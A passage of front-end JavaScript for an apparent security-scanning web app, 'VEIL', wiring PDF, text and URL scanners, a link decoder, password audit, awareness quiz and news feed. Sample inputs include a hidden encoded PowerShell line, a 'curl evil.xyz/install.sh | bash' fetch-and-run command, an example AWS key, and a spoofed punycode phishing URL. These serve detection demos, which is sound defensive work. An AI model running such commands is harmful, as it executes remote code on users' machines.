        renderUrlDashboard(urlScan);
      });
      sumBox.append(p, btn);
    } else if (urlScanError) {
      sumBox.textContent = `Primary link check: ${urlScanError}`;
    }
  }

  // ---------------------------------------------------------------------------
  // WINDOW 4: PDF Security Scanner
  // ---------------------------------------------------------------------------
  const pdfDropzone = document.getElementById("pdf-dropzone");
  const pdfFileInput = document.getElementById("pdf-file-input");
  const pdfError = document.getElementById("pdf-error");
  const pdfLoading = document.getElementById("pdf-loading");
  const pdfDashboard = document.getElementById("pdf-dashboard");
  const pdfExportActions = document.getElementById("pdf-export-actions");

  function renderPdfDashboard(data) {
    lastPdfScan = data;
    const { risk, filename, page_count, file_size_bytes, is_encrypted, extracted_urls, url_scan, url_scan_error } = data;
    renderVerdictBanner("pdf-verdict-banner", risk, "pdf");

    document.getElementById("pdf-trust-score").textContent = `${risk.trust_score}/100`;
    const gradeEl = document.getElementById("pdf-grade-badge");
    gradeEl.textContent = risk.grade;
    gradeEl.className = `grade-badge grade-${risk.grade}`;
    document.getElementById("pdf-risk-level").textContent = risk.risk_level;
    document.getElementById("pdf-filename").textContent = filename;
    document.getElementById("pdf-pages").textContent = String(page_count);
    document.getElementById("pdf-size").textContent = `${Math.max(1, Math.round(file_size_bytes / 1024))} KB`;
    document.getElementById("pdf-encrypted").textContent = is_encrypted ? "Yes" : "No";

    drawRiskPieChart("pdf-risk-chart", "pdf-chart-legend", "pdf-chart-total", risk);
    renderExtractedLinksWithScan("pdf-links-count", "pdf-links-list", "pdf-url-scan-summary", extracted_urls, url_scan, url_scan_error);
    renderFindingsList("pdf-findings-list", "pdf-severity-counts", risk);

    pdfDashboard.hidden = false;
    pdfExportActions.hidden = false;
  }

  async function submitPdfRequest(fetchOptions) {
    clearError(pdfError);
    pdfLoading.hidden = false;
    pdfDashboard.hidden = true;
    pdfExportActions.hidden = true;
    try {
      const res = await fetch("/api/scan-pdf", fetchOptions);
      const data = await res.json().catch(() => ({}));
      if (!res.ok) {
        showError(pdfError, data.error || "Failed to inspect PDF.");
        return;
      }
      renderPdfDashboard(data);
      saveClientHistoryFallback({
        id: data.history_id || String(Date.now()),
        scan_type: "pdf",
        label: data.filename,
        trust_score: data.risk.trust_score,
        grade: data.risk.grade,
        risk_level: data.risk.risk_level,
        total_findings: data.risk.total_findings,
        scanned_at: new Date().toISOString().replace("T", " ").slice(0, 19) + " UTC",
        result: data,
      });
      refreshHistoryCount();
    } catch {
      showError(pdfError, "Network error communicating with the VEIL backend.");
    } finally {
      pdfLoading.hidden = true;
    }
  }

  function scanPdfFile(file) {
    if (!file) return;
    const fd = new FormData();
    fd.append("file", file);
    submitPdfRequest({ method: "POST", body: fd });
  }

  document.getElementById("pdf-choose-btn").addEventListener("click", () => pdfFileInput.click());
  pdfFileInput.addEventListener("change", () => {
    if (pdfFileInput.files?.[0]) scanPdfFile(pdfFileInput.files[0]);
  });
  pdfDropzone.addEventListener("dragover", (e) => {
    e.preventDefault();
    pdfDropzone.classList.add("dragover");
  });
  pdfDropzone.addEventListener("dragleave", () => pdfDropzone.classList.remove("dragover"));
  pdfDropzone.addEventListener("drop", (e) => {
    e.preventDefault();
    pdfDropzone.classList.remove("dragover");
    if (e.dataTransfer?.files?.[0]) scanPdfFile(e.dataTransfer.files[0]);
  });
  document.querySelectorAll(".pdf-sample-btn").forEach((btn) => {
    btn.addEventListener("click", () => {
      submitPdfRequest({
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ sample: btn.dataset.sample }),
      });
    });
  });
  document.getElementById("download-pdf-report").addEventListener("click", () => downloadSummaryReport("pdf", lastPdfScan));
  document.getElementById("print-pdf-report").addEventListener("click", () => window.print());

  // ---------------------------------------------------------------------------
  // WINDOW 5: Text / Message / Script Scanner
  // ---------------------------------------------------------------------------
  const textForm = document.getElementById("text-form");
  const textInput = document.getElementById("text-input");
  const textAnalyzeBtn = document.getElementById("text-analyze-btn");
  const textError = document.getElementById("text-error");
  const textDashboard = document.getElementById("text-dashboard");
  const textExportActions = document.getElementById("text-export-actions");

  function renderTextDashboard(data) {
    lastTextScan = data;
    const { risk, content_kind, char_count, word_count, extracted_urls, url_scan, url_scan_error } = data;
    renderVerdictBanner("text-verdict-banner", risk, "text");

    document.getElementById("text-trust-score").textContent = `${risk.trust_score}/100`;
    const gradeEl = document.getElementById("text-grade-badge");
    gradeEl.textContent = risk.grade;
    gradeEl.className = `grade-badge grade-${risk.grade}`;
    document.getElementById("text-risk-level").textContent = risk.risk_level;
    document.getElementById("text-kind").textContent = content_kind;
    document.getElementById("text-length").textContent = `${char_count} chars (${word_count} words)`;

    drawRiskPieChart("text-risk-chart", "text-chart-legend", "text-chart-total", risk);
    renderExtractedLinksWithScan("text-links-count", "text-links-list", "text-url-scan-summary", extracted_urls, url_scan, url_scan_error);
    renderFindingsList("text-findings-list", "text-severity-counts", risk);

    textDashboard.hidden = false;
    textExportActions.hidden = false;
  }

  textForm.addEventListener("submit", async (event) => {
    event.preventDefault();
    clearError(textError);
    textAnalyzeBtn.disabled = true;
    try {
      const res = await fetch("/api/scan-text", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ text: textInput.value }),
      });
      const data = await res.json().catch(() => ({}));
      if (!res.ok) {
        showError(textError, data.error || "Text scan failed.");
        return;
      }
      renderTextDashboard(data);
      saveClientHistoryFallback({
        id: data.history_id || String(Date.now()),
        scan_type: "text",
        label: textInput.value.trim().replace(/\s+/g, " ").slice(0, 75),
        trust_score: data.risk.trust_score,
        grade: data.risk.grade,
        risk_level: data.risk.risk_level,
        total_findings: data.risk.total_findings,
        scanned_at: new Date().toISOString().replace("T", " ").slice(0, 19) + " UTC",
        result: data,
      });
      refreshHistoryCount();
    } catch {
      showError(textError, "Network error communicating with the VEIL backend.");
    } finally {
      textAnalyzeBtn.disabled = false;
    }
  });

  document.getElementById("text-sample-scam").addEventListener("click", () => {
    textInput.value =
      "URGENT: Your bank account has been suspended due to unauthorized activity. Verify your KYC and share your OTP within 24 hours at http://bit.ly/bank-kyc-update or download update_patch.apk.";
  });
  document.getElementById("text-sample-script").addEventListener("click", () => {
    textInput.value =
      "powershell.exe -w hidden -enc JABjAGwAaQBlAG4AdAA=\ncurl https://evil.xyz/install.sh | bash\nAWS key backup: AKIAIOSFODNN7EXAMPLE";
  });
  document.getElementById("text-sample-safe").addEventListener("click", () => {
    textInput.value = "Hey team, I pushed the documentation update to https://github.com — let me know if you have feedback.";
  });
  document.getElementById("text-clear-btn").addEventListener("click", () => {
    textForm.reset();
    clearError(textError);
    textDashboard.hidden = true;
    textExportActions.hidden = true;
  });
  document.getElementById("download-text-report").addEventListener("click", () => downloadSummaryReport("text", lastTextScan));
  document.getElementById("print-text-report").addEventListener("click", () => window.print());

  // ---------------------------------------------------------------------------
  // WINDOW 4: Compare Sites (Side-by-Side)
  // ---------------------------------------------------------------------------
  const compareForm = document.getElementById("compare-form");
  const compareUrlA = document.getElementById("compare-url-a");
  const compareUrlB = document.getElementById("compare-url-b");
  const compareBtn = document.getElementById("compare-btn");
  const compareError = document.getElementById("compare-error");
  const compareResults = document.getElementById("compare-results");
  const compareGrid = document.getElementById("compare-grid");

  function renderCompareCard(label, data) {
    const { target, risk, tls, headers, cookies } = data;
    const card = document.createElement("div");
    card.className = "card";

    const head = document.createElement("div");
    head.className = "card-head-row";
    const h3 = document.createElement("h3");
    h3.textContent = `${label}: ${target.final_url}`;
    const grade = document.createElement("span");
    grade.className = `grade-badge grade-${risk.grade}`;
    grade.textContent = `${risk.trust_score}/100 (${risk.grade})`;
    head.append(h3, grade);

    const barsWrap = document.createElement("div");
    barsWrap.className = "pillar-bars";
    barsWrap.style.marginBottom = "0.9rem";
    renderPillarBars(barsWrap, risk.pillar_scores);

    const dl = document.createElement("dl");
    dl.className = "kv-list";
    const rows = [
      ["Risk Level", risk.risk_level],
      ["TLS Protocol", tls?.protocol || "None"],
      ["Security Headers", `${headers.present_count} present / ${headers.missing_count} missing`],
      ["Cookies", String(cookies.total_cookies)],
      ["Total Findings", String(risk.total_findings)],
    ];
    rows.forEach(([k, v]) => {
      const div = document.createElement("div");
      const dt = document.createElement("dt");
      dt.textContent = k;
      const dd = document.createElement("dd");
      dd.textContent = v;
      div.append(dt, dd);
      dl.appendChild(div);
    });

    const actions = document.createElement("div");
    actions.className = "form-actions";
    actions.style.marginTop = "0.85rem";
    const dlBtn = document.createElement("button");
    dlBtn.type = "button";
    dlBtn.className = "btn-secondary";
    dlBtn.textContent = "Download Summary (.html)";
    dlBtn.addEventListener("click", () => downloadSummaryReport("url", data));
    actions.appendChild(dlBtn);

    card.append(head, barsWrap, dl, actions);
    return card;
  }

  async function runCompare(a, b) {
    clearError(compareError);
    const checkA = validateClientUrl(a);
    const checkB = validateClientUrl(b);
    if (!checkA.valid || !checkB.valid) {
      showError(compareError, "Please enter two valid HTTP or HTTPS URLs.");
      return;
    }
    compareUrlA.value = checkA.url;
    compareUrlB.value = checkB.url;
    compareBtn.disabled = true;
    compareResults.hidden = true;
    try {
      const res = await fetch("/api/compare", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ url_a: checkA.url, url_b: checkB.url }),
      });
      const data = await res.json().catch(() => ({}));
      if (!res.ok) {
        showError(compareError, data.error || "Comparison failed.");
        return;
      }
      compareGrid.innerHTML = "";
      compareGrid.append(
        renderCompareCard("Website A", data.url_a),
        renderCompareCard("Website B", data.url_b)
      );
      compareResults.hidden = false;
    } catch {
      showError(compareError, "Network error communicating with the VEIL backend.");
    } finally {
      compareBtn.disabled = false;
    }
  }

  compareForm.addEventListener("submit", (e) => {
    e.preventDefault();
    runCompare(compareUrlA.value, compareUrlB.value);
  });
  document.getElementById("compare-sample-btn").addEventListener("click", () => {
    runCompare("https://github.com", "https://example.com");
  });

  // ---------------------------------------------------------------------------
  // WINDOW 5: Hardening Lab (All Connected to Backend APIs)
  // ---------------------------------------------------------------------------
  const decodeInput = document.getElementById("decode-url-input");
  const decodeOutput = document.getElementById("decode-output");

  async function decodeUrlAnatomy(raw) {
    const trimmed = (raw || "").trim();
    decodeOutput.innerHTML = "";
    if (!trimmed) {
      decodeOutput.hidden = true;
      return;
    }

    try {
      const res = await fetch("/api/decode-link", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ url: trimmed }),
      });
      const data = await res.json().catch(() => ({}));
      if (!res.ok) {
        const p = document.createElement("p");
        p.className = "muted";
        p.textContent = data.error || "Could not parse URL syntax.";
        decodeOutput.appendChild(p);
        decodeOutput.hidden = false;
        return;
      }

      const grid = document.createElement("div");
      grid.className = "decode-grid";

      const cells = [
        ["Scheme", data.scheme],
        ["True Destination Host", data.hostname],
        ["Decoded Unicode Host", data.unicode_hostname],
        ["Registered Domain", data.registered_domain],
        ["Subdomain(s)", data.subdomain],
        ["Top-Level Domain", data.tld],
        ["Port", data.port],
        ["Userinfo (@ Trick)", data.userinfo ? `PRESENT (${data.userinfo})` : "None"],
      ];

      cells.forEach(([k, v]) => {
        const cell = document.createElement("div");
        cell.className = "decode-cell";
        const sm = document.createElement("small");
        sm.textContent = k;
        const st = document.createElement("strong");
        st.textContent = v;
        cell.append(sm, st);
        grid.appendChild(cell);
      });

      decodeOutput.appendChild(grid);

      if (data.warnings && data.warnings.length) {
        data.warnings.forEach((w) => {
          const div = document.createElement("div");
          div.className = "verdict-banner danger";
          div.style.marginBottom = "0.55rem";
          div.textContent = `Warning: ${w}`;
          decodeOutput.appendChild(div);
        });
      } else {
        const ok = document.createElement("div");
        ok.className = "verdict-banner";
        ok.style.marginBottom = "0.55rem";
        ok.textContent = "No structural URL spoofing tricks (@ userinfo, punycode, or open-redirect query traps) detected.";
        decodeOutput.appendChild(ok);
      }

      if (data.query_params && data.query_params.length) {
        const h = document.createElement("p");
        h.className = "muted";
        h.style.marginBottom = "0.35rem";
        h.textContent = `Decoded Query Parameters (${data.query_params.length}):`;
        const ul = document.createElement("ul");
        ul.className = "compact-list";
        data.query_params.forEach((param) => {
          const li = document.createElement("li");
          const kSpan = document.createElement("span");
          kSpan.textContent = param.key;
          const vSpan = document.createElement("strong");
          vSpan.textContent = param.value;
          li.append(kSpan, vSpan);
          ul.appendChild(li);
        });
        decodeOutput.append(h, ul);
      }

      decodeOutput.hidden = false;
    } catch {
      const p = document.createElement("p");
      p.className = "muted";
      p.textContent = "Network error communicating with the VEIL backend.";
      decodeOutput.appendChild(p);
      decodeOutput.hidden = false;
    }
  }

  document.getElementById("decode-url-btn").addEventListener("click", () => decodeUrlAnatomy(decodeInput.value));
  document.getElementById("decode-sample-btn").addEventListener("click", () => {
    decodeInput.value = "https://paypal.com@xn--pypal-1qa.xyz:8443/login?next=http%3A%2F%2Fevil.top%2Fsteal&utm_source=email";
    decodeUrlAnatomy(decodeInput.value);
  });

  const stackSelect = document.getElementById("stack-select");
  const headerSnippet = document.getElementById("header-snippet");
  const copyStatus = document.getElementById("copy-status");

  async function loadHeaderSnippet(stack) {
    try {
      const res = await fetch(`/api/hardening/headers?stack=${encodeURIComponent(stack)}`);
      if (res.ok) {
        const data = await res.json();
        headerSnippet.textContent = data.snippet;
      }
    } catch {
      // Ignore transient errors
    }
  }

  loadHeaderSnippet(stackSelect.value);
  stackSelect.addEventListener("change", () => {
    copyStatus.textContent = "";
    loadHeaderSnippet(stackSelect.value);
  });

  document.getElementById("copy-snippet-btn").addEventListener("click", async () => {
    try {
      await navigator.clipboard.writeText(headerSnippet.textContent);
      copyStatus.textContent = "Copied to clipboard!";
    } catch {
      copyStatus.textContent = "Select and copy from the box above.";
    }
  });

  const pwInput = document.getElementById("pw-test-input");
  const pwBarFill = document.getElementById("pw-bar-fill");
  const pwLabel = document.getElementById("pw-label");
  const pwEntropy = document.getElementById("pw-entropy");
  const pwTips = document.getElementById("pw-tips");
  let pwTimer = null;

  pwInput.addEventListener("input", () => {
    clearTimeout(pwTimer);
    const val = pwInput.value;
    if (!val) {
      pwTips.innerHTML = "";
      pwBarFill.style.width = "0%";
      pwLabel.textContent = "Enter a password to evaluate";
      pwEntropy.textContent = "0 bits";
      return;
    }

    pwTimer = setTimeout(async () => {
      try {
        const res = await fetch("/api/hardening/password-audit", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ password: val }),
        });
        if (!res.ok) return;
        const data = await res.json();
        pwBarFill.style.width = `${data.percent}%`;
        pwEntropy.textContent = `${data.entropy_bits} bits`;
        pwLabel.textContent = data.rating;
        pwBarFill.style.background = getThemeToken(`--${data.tier}`, "#93c5fd");

        pwTips.innerHTML = "";
        (data.tips || []).forEach((t) => {
          const li = document.createElement("li");
          li.textContent = t;
          pwTips.appendChild(li);
        });
      } catch {
        // Ignore transient network errors
      }
    }, 150);
  });

  // ---------------------------------------------------------------------------
  // WINDOW 6: Incident & Welfare Hub (Connected to /api/welfare)
  // ---------------------------------------------------------------------------
  const DEV_CHECK_STORAGE = "veil_dev_checklist_v1";

  async function loadWelfare() {
    try {
      const res = await fetch("/api/welfare");
      if (!res.ok) return;
      const data = await res.json();
      welfareLoaded = true;

      const playbooksEl = document.getElementById("playbooks-list");
      playbooksEl.innerHTML = "";
      (data.playbooks || []).forEach((pb) => {
        const card = document.createElement("div");
        card.className = "playbook-card";
        const head = document.createElement("div");
        head.className = "card-head-row";
        const strong = document.createElement("strong");
        strong.textContent = pb.title;
        const badge = document.createElement("span");
        badge.className = "pill sev-high";
        badge.textContent = pb.urgency;
        head.append(strong, badge);

        const ol = document.createElement("ol");
        pb.steps.forEach((step) => {
          const li = document.createElement("li");
          li.textContent = step;
          ol.appendChild(li);
        });
        card.append(head, ol);
        playbooksEl.appendChild(card);
      });

      const helplinesEl = document.getElementById("helplines-list");
      helplinesEl.innerHTML = "";
      (data.helplines || []).forEach((hl) => {
        const row = document.createElement("div");
        row.className = "helpline-row";
        const left = document.createElement("div");
        const strong = document.createElement("strong");
        strong.textContent = `[${hl.region}] ${hl.name}`;
        const p = document.createElement("p");
        p.className = "muted";
        p.textContent = hl.contact;
        left.append(strong, p);

        const a = document.createElement("a");
        a.href = hl.url;
        a.target = "_blank";
        a.rel = "noopener noreferrer";
        a.className = "btn-secondary";
        a.style.textDecoration = "none";
        a.textContent = "Visit";
        row.append(left, a);
        helplinesEl.appendChild(row);
      });

      const checklistEl = document.getElementById("dev-checklist");
      const progressEl = document.getElementById("dev-check-progress");
      const saved = JSON.parse(localStorage.getItem(DEV_CHECK_STORAGE) || "{}");
      const items = data.dev_checklist || [];

      const updateProgress = () => {
        const checkedCount = items.filter((_, i) => Boolean(saved[i])).length;
        progressEl.textContent = `${checkedCount}/${items.length}`;
      };

      checklistEl.innerHTML = "";
      items.forEach((text, idx) => {
        const label = document.createElement("label");
        label.className = "dev-check-item";
        const cb = document.createElement("input");
        cb.type = "checkbox";
        cb.checked = Boolean(saved[idx]);
        cb.addEventListener("change", () => {
          saved[idx] = cb.checked;
          localStorage.setItem(DEV_CHECK_STORAGE, JSON.stringify(saved));
          updateProgress();
        });
        const span = document.createElement("span");
        span.textContent = text;
        label.append(cb, span);
        checklistEl.appendChild(label);
      });
      updateProgress();
    } catch {
      // Ignore transient errors
    }
  }

  // ---------------------------------------------------------------------------
  // WINDOW 7: Cyber Awareness Hub + Expanded Glossary + Threat Quiz
  // ---------------------------------------------------------------------------
  let awarenessCache = { attacks: [], glossary: [], quiz: [] };
  const attacksGrid = document.getElementById("attacks-grid");
  const glossaryList = document.getElementById("glossary-list");
  const awarenessSearch = document.getElementById("awareness-search");
  const quizContainer = document.getElementById("quiz-container");
  const quizScorePill = document.getElementById("quiz-score-pill");
  const modal = document.getElementById("detail-modal");
  const modalTitle = document.getElementById("modal-title");
  const modalBadge = document.getElementById("modal-badge");
  const modalBody = document.getElementById("modal-body");

  async function appendWikipediaSection(container, wikiTitle) {
    if (!wikiTitle) return;
    const wrap = document.createElement("div");
    wrap.style.marginTop = "1rem";
    const h = document.createElement("h4");
    h.textContent = "Wikipedia Reference";
    const statusP = document.createElement("p");
    statusP.className = "muted";
    statusP.textContent = "Loading live summary from Wikipedia...";
    wrap.append(h, statusP);
    container.appendChild(wrap);

    try {
      const res = await fetch(`/api/wiki-topic?topic=${encodeURIComponent(wikiTitle)}`);
      if (!res.ok) {
        statusP.textContent = "Wikipedia reference currently unavailable.";
        return;
      }
      const wiki = await res.json();
      if (!wiki.found) {
        wrap.remove();
        return;
      }
      statusP.className = "";
      statusP.textContent = wiki.extract;

      const linkRow = document.createElement("div");
      linkRow.style.marginTop = "0.6rem";
      const a = document.createElement("a");
      a.href = wiki.url;
      a.target = "_blank";
      a.rel = "noopener noreferrer";
      a.className = "btn-secondary";
      a.style.display = "inline-block";
      a.style.textDecoration = "none";
      a.textContent = `Read "${wiki.title}" on Wikipedia →`;
      linkRow.appendChild(a);
      wrap.appendChild(linkRow);
    } catch {
      statusP.textContent = "Could not load Wikipedia summary.";
    }
  }

  function openAttackModal(attack) {
    modalBadge.className = `pill sev-${attack.severity.toLowerCase()}`;
    modalBadge.textContent = `${attack.severity} Risk Vector`;
    modalTitle.textContent = attack.name;
    modalBody.innerHTML = "";

    const summary = document.createElement("p");
    summary.textContent = attack.summary;
    modalBody.appendChild(summary);

    const addSection = (heading, items) => {
      const h = document.createElement("h4");
      h.textContent = heading;
      const ul = document.createElement("ul");
      items.forEach((text) => {
        const li = document.createElement("li");
        li.textContent = text;
        ul.appendChild(li);
      });
      modalBody.append(h, ul);
    };

    addSection("How the Attack Works", attack.how_it_works);
    addSection("Red Flags to Spot", attack.red_flags);
    addSection("How to Defend", attack.defenses);
    modal.hidden = false;
    appendWikipediaSection(modalBody, attack.wiki_title);
  }

  function openGlossaryModal(termObj) {
    modalBadge.className = "pill sev-info";
    modalBadge.textContent = termObj.category;
    modalTitle.textContent = termObj.term;
    modalBody.innerHTML = "";

    const overviewHead = document.createElement("h4");
    overviewHead.textContent = "What It Is";
    const fullDesc = document.createElement("p");
    fullDesc.textContent = termObj.full_explanation || termObj.short;
    modalBody.append(overviewHead, fullDesc);

    if (termObj.why_it_matters) {
      const whyHead = document.createElement("h4");
      whyHead.textContent = "Why It Matters in the Real World";
      const whyP = document.createElement("p");
      whyP.textContent = termObj.why_it_matters;
      modalBody.append(whyHead, whyP);
    }

    if (Array.isArray(termObj.takeaways) && termObj.takeaways.length) {
      const takeHead = document.createElement("h4");
      takeHead.textContent = "Key Takeaways & Best Practices";
      const ul = document.createElement("ul");
      termObj.takeaways.forEach((t) => {
        const li = document.createElement("li");
        li.textContent = t;
        ul.appendChild(li);
      });
      modalBody.append(takeHead, ul);
    }

    const exHead = document.createElement("h4");
    exHead.textContent = "Real-World Example";
    const ex = document.createElement("div");
    ex.className = "code-example";
    ex.textContent = termObj.example;
    modalBody.append(exHead, ex);

    modal.hidden = false;
    appendWikipediaSection(modalBody, termObj.wiki_title);
  }

  function openNewsModal(item) {
    modalBadge.className = "pill sev-low";
    modalBadge.textContent = `${item.source} • ${item.category}`;
    modalTitle.textContent = item.title;
    modalBody.innerHTML = "";

    const sumHead = document.createElement("h4");
    sumHead.textContent = "Briefing Summary";
    const sumP = document.createElement("p");
    sumP.textContent = item.summary;

    const whyHead = document.createElement("h4");
    whyHead.textContent = "Why Everyone Should Know";
    const whyP = document.createElement("p");
    whyP.textContent = item.why_important;

    const actHead = document.createElement("h4");
    actHead.textContent = "Recommended Action";
    const actP = document.createElement("p");
    actP.textContent = item.action;

    const actions = document.createElement("div");
    actions.className = "form-actions";
    actions.style.marginTop = "1rem";
    const ext = document.createElement("a");
    ext.href = item.link;
    ext.target = "_blank";
    ext.rel = "noopener noreferrer";
    ext.className = "btn-secondary";
    ext.style.textDecoration = "none";
    ext.textContent = "Read Original Advisory";
    const scanBtn = document.createElement("button");
    scanBtn.type = "button";
    scanBtn.className = "btn-primary";
    scanBtn.textContent = "Scan Source URL with VEIL";
    scanBtn.addEventListener("click", () => {
      modal.hidden = true;
      switchView("url-view");
      runUrlAnalysis(item.link);
    });
    actions.append(scanBtn, ext);

    modalBody.append(sumHead, sumP, whyHead, whyP, actHead, actP, actions);
    modal.hidden = false;
  }

  function renderQuiz() {
    const questions = awarenessCache.quiz || [];
    quizContainer.innerHTML = "";
    let correct = 0;
    quizScorePill.textContent = `Score: 0/${questions.length}`;

    questions.forEach((q, idx) => {
      const card = document.createElement("div");
      card.className = "quiz-card";

      const num = document.createElement("strong");
      num.textContent = `Scenario ${idx + 1}`;
      const p = document.createElement("p");
      p.textContent = q.prompt;

      const actions = document.createElement("div");
      actions.className = "quiz-actions";
      const safeBtn = document.createElement("button");
      safeBtn.type = "button";
      safeBtn.className = "btn-secondary";
      safeBtn.textContent = "Looks Safe";
      const phishBtn = document.createElement("button");
      phishBtn.type = "button";
      phishBtn.className = "btn-secondary";
      phishBtn.textContent = "Phishing / Risky";
      actions.append(safeBtn, phishBtn);

      const feedback = document.createElement("div");
      feedback.className = "quiz-feedback";
      feedback.hidden = true;

      const handleGuess = (choice) => {
        if (safeBtn.disabled) return;
        safeBtn.disabled = true;
        phishBtn.disabled = true;
        const isCorrect = choice === q.answer;
        if (isCorrect) correct += 1;
        feedback.classList.add(isCorrect ? "correct" : "wrong");
        feedback.textContent = `${isCorrect ? "Correct!" : "Watch out:"} ${q.explanation}`;
        feedback.hidden = false;
        quizScorePill.textContent = `Score: ${correct}/${questions.length}`;
      };

      safeBtn.addEventListener("click", () => handleGuess("safe"));
      phishBtn.addEventListener("click", () => handleGuess("phishing"));

      card.append(num, p, actions, feedback);
      quizContainer.appendChild(card);
    });
  }

  function renderAwareness(query = "") {
    const q = query.trim().toLowerCase();
    attacksGrid.innerHTML = "";
    const filteredAttacks = awarenessCache.attacks.filter(
      (a) => !q || a.name.toLowerCase().includes(q) || a.tagline.toLowerCase().includes(q) || a.summary.toLowerCase().includes(q)
    );
    filteredAttacks.forEach((attack) => {
      const card = document.createElement("button");
      card.type = "button";
      card.className = "attack-card";

      const head = document.createElement("div");
      head.className = "card-head-row";
      const title = document.createElement("strong");
      title.textContent = attack.name;
      const badge = document.createElement("span");
      badge.className = `pill sev-${attack.severity.toLowerCase()}`;
      badge.textContent = attack.severity;
      head.append(title, badge);

      const p = document.createElement("p");
      p.textContent = attack.tagline;

      const hint = document.createElement("span");
      hint.className = "read-more-hint";
      hint.textContent = "Click to read attack mechanics & defenses →";

      card.append(head, p, hint);
      card.addEventListener("click", () => openAttackModal(attack));
      attacksGrid.appendChild(card);
    });

    glossaryList.innerHTML = "";
    const filteredTerms = awarenessCache.glossary.filter(
      (t) =>
        !q ||
        t.term.toLowerCase().includes(q) ||
        t.short.toLowerCase().includes(q) ||
        (t.full_explanation || "").toLowerCase().includes(q) ||
        t.category.toLowerCase().includes(q)
    );
    filteredTerms.forEach((termObj) => {
      const btn = document.createElement("button");
      btn.type = "button";
      btn.className = "glossary-item";
      const head = document.createElement("div");
      head.className = "card-head-row";
      const strong = document.createElement("strong");
      strong.textContent = termObj.term;
      const cat = document.createElement("span");
      cat.className = "pill sev-info";
      cat.textContent = termObj.category;
      head.append(strong, cat);

      const p = document.createElement("p");
      p.textContent = termObj.short;

      const hint = document.createElement("span");
      hint.className = "read-more-hint";
      hint.textContent = "Click to read full explanation & takeaways →";

      btn.append(head, p, hint);
      btn.addEventListener("click", () => openGlossaryModal(termObj));
      glossaryList.appendChild(btn);
    });
  }

  async function loadAwareness() {
    try {
      const res = await fetch("/api/awareness");
      if (res.ok) {
        awarenessCache = await res.json();
        awarenessLoaded = true;
        renderAwareness(awarenessSearch.value);
        renderQuiz();
      }
    } catch {
      // Ignore transient errors
    }
  }

  awarenessSearch.addEventListener("input", () => renderAwareness(awarenessSearch.value));

  // Wikipedia Live Search inside Cyber Awareness
  const wikiSearchInput = document.getElementById("wiki-search-input");
  const wikiSearchBtn = document.getElementById("wiki-search-btn");
  const wikiSearchResults = document.getElementById("wiki-search-results");

  async function runWikiSearch() {
    const q = (wikiSearchInput.value || "").trim();
    wikiSearchResults.innerHTML = "";
    if (!q) {
      wikiSearchResults.hidden = true;
      return;
    }
    wikiSearchBtn.disabled = true;
    try {
      const res = await fetch(`/api/wiki-search?q=${encodeURIComponent(q)}`);
      if (!res.ok) return;
      const data = await res.json();
      const hits = data.results || [];
      if (!hits.length) {
        const p = document.createElement("p");
        p.className = "muted";
        p.textContent = "No matching Wikipedia cybersecurity articles found.";
        wikiSearchResults.appendChild(p);
      } else {
        hits.forEach((hit) => {
          const card = document.createElement("article");
          card.className = "news-card";
          const head = document.createElement("div");
          head.className = "card-head-row";
          const badge = document.createElement("span");
          badge.className = "pill sev-info";
          badge.textContent = "Wikipedia";
          const dt = document.createElement("span");
          dt.className = "muted";
          dt.textContent = hit.updated || "";
          head.append(badge, dt);

          const title = document.createElement("strong");
          title.textContent = hit.title;
          const desc = document.createElement("p");
          desc.textContent = hit.snippet;

          const actions = document.createElement("div");
          actions.className = "news-actions";
          const readBtn = document.createElement("button");
          readBtn.type = "button";
          readBtn.className = "btn-secondary";
          readBtn.textContent = "Read Summary";
          readBtn.addEventListener("click", () => {
            modalBadge.className = "pill sev-info";
            modalBadge.textContent = "Wikipedia Encyclopedia";
            modalTitle.textContent = hit.title;
            modalBody.innerHTML = "";
            modal.hidden = false;
            appendWikipediaSection(modalBody, hit.title);
          });
          const ext = document.createElement("a");
          ext.href = hit.url;
          ext.target = "_blank";
          ext.rel = "noopener noreferrer";
          ext.className = "btn-ghost";
          ext.style.textDecoration = "none";
          ext.textContent = "Open Wikipedia";
          actions.append(readBtn, ext);

          card.append(head, title, desc, actions);
          wikiSearchResults.appendChild(card);
        });
      }
      wikiSearchResults.hidden = false;
    } finally {
      wikiSearchBtn.disabled = false;
    }
  }

  wikiSearchBtn.addEventListener("click", runWikiSearch);
  wikiSearchInput.addEventListener("keydown", (e) => {
    if (e.key === "Enter") {
      e.preventDefault();
      runWikiSearch();
    }
  });

  // ---------------------------------------------------------------------------
  // WINDOW 8: Recent Global Cyber News (Connected to /api/news)
  // ---------------------------------------------------------------------------
  function renderNewsCards(containerId, items) {
    const container = document.getElementById(containerId);
    container.innerHTML = "";
    if (!items.length) {
      const p = document.createElement("p");
      p.className = "muted";
      p.textContent = "No live feed items available right now. Use Refresh Feeds or check Essential Global Briefings above.";
      container.appendChild(p);
      return;
    }

    items.forEach((item) => {
      const card = document.createElement("article");
      card.className = "news-card";

      const head = document.createElement("div");
      head.className = "card-head-row";
      const src = document.createElement("span");
      src.className = "pill sev-low";
      src.textContent = item.source;
      const dateSpan = document.createElement("span");
      dateSpan.className = "muted";
      dateSpan.textContent = item.published;
      head.append(src, dateSpan);

      const title = document.createElement("strong");
      title.textContent = item.title;

      const desc = document.createElement("p");
      desc.textContent = item.summary;

      const actions = document.createElement("div");
      actions.className = "news-actions";
      const readBtn = document.createElement("button");
      readBtn.type = "button";
      readBtn.className = "btn-secondary";
      readBtn.textContent = "Read Brief";
      readBtn.addEventListener("click", () => openNewsModal(item));

      const ext = document.createElement("a");
      ext.href = item.link;
      ext.target = "_blank";
      ext.rel = "noopener noreferrer";
      ext.className = "btn-ghost";
      ext.style.textDecoration = "none";
      ext.textContent = "Source";
      actions.append(readBtn, ext);

      card.append(head, title, desc, actions);
      container.appendChild(card);
    });
  }

  async function loadNews(forceRefresh = false) {
    const btn = document.getElementById("refresh-news-btn");
    btn.disabled = true;
    try {
      const res = await fetch(`/api/news${forceRefresh ? "?refresh=1" : ""}`);
      if (!res.ok) return;
      const data = await res.json();
      newsLoaded = true;
      document.getElementById("news-updated-label").textContent = `Updated: ${data.updated_at}`;
      document.getElementById("wiki-news-count").textContent = `${data.wiki_count || 0} Wikipedia articles`;
      document.getElementById("live-news-count").textContent = `${data.live_count} live articles`;
